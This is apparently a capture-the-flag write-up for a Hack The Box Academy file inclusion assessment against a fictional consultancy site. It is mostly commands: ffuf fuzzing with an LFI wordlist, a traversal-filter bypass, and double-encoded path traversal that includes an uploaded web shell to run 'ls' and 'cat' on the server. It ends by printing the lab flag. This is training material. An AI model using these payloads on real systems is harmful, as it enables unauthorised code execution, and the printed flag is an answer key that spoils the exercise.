---
icon: shield-halved
noIndex: true
---


# Skills assessment

## Skills Assessment - File Inclusion

### Scenario

You have been contracted by `Sumace Consulting Gmbh` to carry out a web application penetration test against their main website. During the kickoff meeting, the CISO mentioned that last year's penetration test resulted in zero findings, however they have added a job application form since then, and so it may be a point of interest.

![Sumace logo, Trusted IT consultants since 1998, services: Identity Access Management, Penetration Testing, ISO27001 Compliance. 'We can do it.' Contact Us button.](https://academy.hackthebox.com/storage/modules/23/sa/1.png)

<details>

<summary>Assess the web application and use a variety of techniques to gain remote code execution and find a flag in the / root directory of the file system. Submit the contents of the flag as your answer.</summary>

{% code overflow="wrap" %}
```bash
ffuf -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt:FUZZ -u 'http://154.57.164.76:30216/api/image.php?p=FUZZ' -fs 0
```
{% endcode %}

{% code overflow="wrap" %}
```bash
curl -s "http://154.57.164.76:30216/api/image.php?p=....//api/application.php"
```
{% endcode %}

{% code overflow="wrap" %}
```bash
curl -s "http://154.57.164.76:30216/contact.php?region=%252e%252e%252fuploads%252ffc023fcacb27a7ad72d605c4e300b389&cmd=ls%20/"
```
{% endcode %}

{% code overflow="wrap" %}
```bash
curl -s "http://154.57.164.76:30216/contact.php?region=%252e%252e%252fuploads%252ffc023fcacb27a7ad72d605c4e300b389&cmd=cat%20flag_09ebca.txt"
```
{% endcode %}

{% code overflow="wrap" %}
```bash
http://154.57.164.76:30216/contact.php?region=%252e%252e%252fuploads%252ffc023fcacb27a7ad72d605c4e300b389&cmd=cat%20/flag_09ebca.txt
```
{% endcode %}

* eedbb78d4800aa45573840ed6bd2d1e3

</details>
